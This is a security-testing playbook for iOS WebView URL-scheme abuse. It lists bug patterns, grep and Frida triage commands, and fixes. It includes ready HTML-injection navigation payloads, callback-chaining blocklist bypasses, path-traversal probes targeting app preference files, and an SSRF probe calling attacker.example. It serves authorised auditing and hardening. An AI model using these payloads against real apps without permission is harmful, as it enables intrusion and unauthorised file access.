# iOS WebView Protocol Handler Field Playbook

## Trust Boundary Model

Every handoff from web content into a native URL resolver is a boundary crossing. Audit each of these transitions as attacker-reachable input:

| Entry point | What it means | Risk if unguarded |
| --- | --- | --- |
| `UIApplication.shared.open(_:)` | Native launch of arbitrary URL | Scheme abuse, IPC to other apps |
| `UIApplication.shared.canOpenURL(_:)` | Availability probe only | Mistaken as validation → launch |
| `WKURLSchemeHandler.start(_:)` | Native code serves the scheme | Local web server on device |
| `WKNavigationDelegate` policy callbacks | WebView decides to navigate | Web → scheme pivot |

Scope split:

- This playbook: WebView / browser-driven scheme abuse.
- Custom URI handler registration, deeplink hijacking, callback stealing: see the app's `Info.plist` `CFBundleURLTypes` audit and deeplink-specific testing.
- `loadFileURL(_:allowingReadAccessTo:)` origin/file exposure: see WebView file-origin testing.
- Claimed `https://` handling / AASA: see Universal Links testing.

Scheme surface inventory to enumerate per target:

| Class | Examples | Typical reachability |
| --- | --- | --- |
| System | `tel:`, `sms:`, `mailto:`, `facetime:` | Global, no app install needed |
| App-registered | `myapp://`, `x-callback-url` style | Requires target installed |
| Browser-internal | `shortcuts://`, `firefox://`, `focus://` | Reachable from web content |
| Native resource | `app://`, `resources://` via `WKURLSchemeHandler` | Only inside the app's WebView |

Core question for every finding: can attacker-controlled content cause the app to open, resolve, or bounce to a scheme/host/path that was not intended to be reachable?

---

## Bug Pattern: Web Content Drives the Next Navigation

**When to use:** Target app renders attacker-influenced HTML, or user-controlled data is injected into the DOM (comments, profile fields, error pages, markdown). No `<script>` required.

**Actions:**

1. Determine whether the WebView's HTML can be influenced by remote or attacker-supplied content.
2. Force navigation without script execution using `meta refresh`, `onerror`, or `onload`.
3. Target a scheme that the app later forwards to `UIApplication.shared.open`, or a browser-internal scheme.
4. Observe whether the WebView or an intermediate app performs the launch.

```
<meta http-equiv="refresh" content="0;url=myapp://debug?action=test">
```

```
<img src=x onerror="location='myapp://debug?action=test'">
```

```
<iframe src="https://attacker.example/blank.html" onload="location='shortcuts://x-callback-url/...'"></iframe>
```

**Notes:** A pivot that leaves the browser context and lands in the app is a scheme-abuse finding even with zero native code involvement.

---

## Bug Pattern: `canOpenURL` Used as Validation

**When to use:** You find `canOpenURL` immediately followed by `open`, or the open call is gated on a prefix check.

**Actions:**

1. Confirm the guard pattern in code or in the decompiled binary.
2. Supply a fully attacker-controlled URL that satisfies the guard.
3. Verify the external app launches.

Anti-pattern:

```
if UIApplication.shared.canOpenURL(url) {
    UIApplication.shared.open(url)
}
```

**Notes:** `canOpenURL` answers "does any installed app handle this scheme". It says nothing about whether the URL is expected or owned by the intended app. Additionally, `LSApplicationQueriesSchemes` gates which schemes `canOpenURL` will even report on iOS 9+ — an empty answer is not proof of safety.

---

## Bug Pattern: Delegate or JS Bridge Opens Arbitrary URLs

**When to use:** The app registers a navigation delegate, a `WKScriptMessageHandler`, or a `createWebViewWith` handler that forwards a URL to native open APIs.

**Actions:**

1. Enumerate candidate handlers and message names.
2. Locate the code path that receives a URL from the web layer.
3. Determine whether the URL is parsed and validated, or passed through raw.
4. Drive it from web content and observe the launch.

Handler signatures worth grepping for:

```
webView(_:decidePolicyFor:decisionHandler:)
webView(_:createWebViewWith:for:windowFeatures:)
WKScriptMessageHandler
```

Message payload keys that commonly carry a URL:

```
url
target
redirect
openExternal
browser
share
download
```

Dangerous pattern:

```
func webView(_ webView: WKWebView, decidePolicyFor action: WKNavigationAction,
             decisionHandler: @escaping (WKNavigationActionPolicy) -> Void) {
    guard let url = action.request.url else { return decisionHandler(.cancel) }
    UIApplication.shared.open(url)
    decisionHandler(.cancel)
}
```

Correct shape of a fix (for comparison in the report):

```
let allowedSchemes = ["tel", "sms", "mailto", "facetime"]
guard let url = action.request.url,
      let comps = URLComponents(url: url, resolvingAgainstBaseURL: false),
      let scheme = comps.scheme?.lowercased(),
      allowedSchemes.contains(scheme),
      comps.host == nil || comps.host == ""
else { return decisionHandler(.cancel) }
```

**Notes:** Reject `javascript:`, `data:`, `file:`, browser-internal schemes, and any custom scheme not required by the business. Parse with `URLComponents` and allow exact scheme/host/path matches, never `hasPrefix`/`contains`.

---

## Bug Pattern: Nested Callback Parameters Re-Open Blocked Schemes

**When to use:** A direct `myapp://` or `fido://` launch was blocked by the app. Do not stop there — the block may be bypassed via an intermediate handler's callback parameters.

**Actions:**

1. Identify apps installed on the device that accept URL parameters (`shortcuts://`, `x-callback-url` handlers, browser-internal schemes).
2. Craft a callback parameter that carries the blocked scheme.
3. Confirm the intermediate app performs the final launch.

```
shortcuts://x-callback-url/?x-success=myapp://debug%3Faction%3Dtest
```

```
shortcuts://x-callback-url/?x-error=myapp://debug%3Faction%3Dtest
```

```
shortcuts://x-callback-url/?x-cancel=myapp://debug%3Faction%3Dtest
```

```
shortcuts://x-callback-url/?url=myapp://debug%3Faction%3Dtest
```

**Notes:** Handler A rejects the scheme directly but still opens `shortcuts://...&x-error=fido://...`; handler B performs the final launch. Blocklists alone are structurally weak against this chaining. Also test double-encoding, mixed-case schemes, and duplicate keys.

---

## Bug Pattern: `WKURLSchemeHandler` as a Private Web Server

**When to use:** The app calls `setURLSchemeHandler(_:forURLScheme:)`.

**Actions:**

1. Find the registered scheme name and the handler implementation.
2. Treat the handler like an embedded HTTP server on the device.
3. Probe each of the following classes:

| Probe class | Payload shape | What to watch |
| --- | --- | --- |
| Path traversal | `app://x/../../Library/Preferences/com.target.plist` | Read of bundle/sandbox files |
| Traversal, encoded | `app://x/%2e%2e/%2e%2e/...` | Filter bypass on canonicalization |
| Arbitrary fetch | `app://proxy?url=https://attacker.example/` | Native-side SSRF |
| Secret exposure | `app://config`, `app://settings`, `app://token` | Predictable path serving secrets |
| Remote origin abuse | Page on `https://attacker.example` requests `app://...` | Origin confusion reaching privileged resources |

```
app://proxy?url=https://attacker.example/canary
```

```
app://assets/%2e%2e/%2e%2e/Library/Preferences/com.example.app.plist
```

**Notes:** Review `start(_:)`/`stop(_:)` with the mindset of a local HTTP server: canonicalize the path, strictly map to known resources, and assume both remote and local pages can request the scheme.

---

## Static Triage

**When to use:** You have source, or you have the IPA/bundle only.

**Actions:**

1. Run the source grep for scheme-handling and bridge sinks.
2. If only the IPA is available, dump `Info.plist` for registered schemes and query schemes, then scan the binary for the same sink symbols.
3. Prioritize the code paths listed below.

Source grep:

```
rg -n 'UIApplication\.shared\.open|canOpenURL|setURLSchemeHandler|WKURLSchemeHandler|decidePolicyFor|createWebViewWith|WKScriptMessageHandler|x-success|x-error|x-cancel|redirect|openExternal' .
```

IPA triage:

```
plutil -p Payload/App.app/Info.plist | rg 'CFBundleURLTypes|LSApplicationQueriesSchemes'
```

```
rabin2 -zzq Payload/App.app/AppBinary | \
rg 'openURL|canOpenURL|decidePolicyForNavigationAction|createWebViewWith|WKURLSchemeHandler|setURLSchemeHandler|loadFileURL:allowingReadAccessToURL:|loadHTMLString:baseURL:|x-success|x-error|x-cancel|shortcuts://|firefox://|focus://'
```

Priority ranking:

| Rank | Signal | Why |
| --- | --- | --- |
| 1 | URL arrives from WebView navigation, DOM message, query param, QR, push payload, remote config | Attacker-controlled origin |
| 2 | Only a `hasPrefix("https")` or `contains("trusted.com")` check | Trivially spoofable |
| 3 | `canOpenURL` immediately followed by `open` | Availability used as security control |
| 4 | Local HTML page or template influenced by user data | Local ≠ trusted |
| 5 | `WKURLSchemeHandler` maps request path directly to file or backend fetch | Local server exposure |

---

## Dynamic Analysis

**When to use:** You have a running build (device or simulator) and want to observe which schemes actually escape the WebView.

**Actions:**

1. Replay candidate custom-scheme URLs against the running app.
2. Trace the native sinks with `frida-trace`.
3. If needed, attach minimal Frida hooks to log the exact URL passed to `canOpenURL`/`open`.
4. Fire the payload families below in order of increasing evasion.

Scheme replay on simulator:

```
xcrun simctl openurl booted 'myapp://debug?action=test'
```

Sink tracing:

```
frida-trace -U 'TargetApp' \
  -m '*[UIApplication canOpenURL:*]' \
  -m '*[UIApplication openURL:*]' \
  -m '*[WKWebView *loadFileURL*]' \
  -m '*[WKWebView *loadHTMLString*]'
```

Frida hooks:

```
Interceptor.attach(ObjC.classes.UIApplication["- canOpenURL:"].implementation, {
  onEnter(args) { console.log("[canOpenURL] " + new ObjC.Object(args[2]).absoluteString()); }
});

Interceptor.attach(ObjC.classes.UIApplication["- openURL:options:completionHandler:"].implementation, {
  onEnter(args) { console.log("[open] " + new ObjC.Object(args[2]).absoluteString()); }
});
```

---

## Payload Matrix

**When to use:** Building the probe set for a dynamic pass.

| Family | Payload | Notes |
| --- | --- | --- |
| Direct system launch | `tel:`, `sms:`, `mailto:`, `facetime:` | Baseline; confirms default-open path |
| Direct app launch | `myapp://...` | Tests registered-scheme handling |
| Helper-app chain | `shortcuts://x-callback-url/...&x-error=myapp://...` | Blocklist bypass |
| Nested redirect | `https://trusted.example/redirect?next=myapp://...` | Trust-looking origin pivot |
| HTML injection | `meta refresh`, `onerror`, `onload` | No script tags required |
| Encoding evasion | mixed-case scheme, `%0a`, `%09`, `%252f`, duplicated keys | Filter-bypass probes |

```
tel:+15550100
```

```
sms:&body=hello
```

```
myapp://debug?action=test
```

```
shortcuts://x-callback-url/?x-error=myapp://debug%3Faction%3Dtest
```

```
https://trusted.example/redirect?next=myapp://debug%3Faction%3Dtest
```

```
<meta http-equiv="refresh" content="0;url=myapp://debug?action=test">
```

```
<img src=x onerror="location='myapp://debug?action=test'">
```

```
myapp://debug?action=%0atest
```

```
myapp://debug?action=%252f%252f
```

**Notes:** When the app exposes a `WKURLSchemeHandler`, request it from attacker-controlled HTML and watch for filesystem or network side effects rather than only UI changes.

---

## Additional Evasion Checks

**When to use:** Direct launches are blocked and you need to establish whether the block is scheme-level or origin-level.

**Actions:**

1. Test whether a non-HTTP, browser-internal scheme reachable from web content bypasses safety checks designed for `http(s)` navigation only.
2. Test whether redirecting from an `https` page to a non-HTTP scheme desynchronizes the visible URL from the actually opened target.
3. Test whether an intermediate handler can reopen a blocked scheme through `x-error`/`x-cancel`/`x-success`/`redirect` parameters.
4. Test double-encoded and mixed-case variants of every blocked scheme.
5. Record whether the app's block decision is based on scheme, on origin, or on neither.

```
https://trusted.example/redirect?next=shortcuts://x-callback-url/?x-cancel=myapp://debug
```

```
MYAPP://debug?action=test
```

```
myapp://debug?action=test&x-error=myapp://other
```

---

## Hardening Baseline

**When to use:** Writing the remediation section of the report or validating a fix.

| Control | Expected property |
| --- | --- |
| Top-level navigation policy | Tiny allowlist, ideally exact `https` origins |
| External launches | Explicit per-scheme exceptions, not the default branch |
| `canOpenURL` usage | Availability check only, never a security decision |
| Custom scheme payloads | Never used as bearer-token transport |
| `WKURLSchemeHandler` paths | Canonicalized, strictly mapped to known resources |
| Unknown / browser-internal / callback params | Denied by default |

**Actions:**

1. Re-test each baseline row against the patched build using the payload matrix above.
2. Confirm the fix rejects by default rather than by enumeration.
3. Confirm the fix applies to nested callback paths, not just direct navigation.
4. Confirm `WKURLSchemeHandler` denies traversal and arbitrary-fetch shapes.

---

## Reference Material

- MASTG-TEST-0077 — Testing WebView Protocol Handlers
- Bypass for CVE-2024-9956 in Safari on iOS
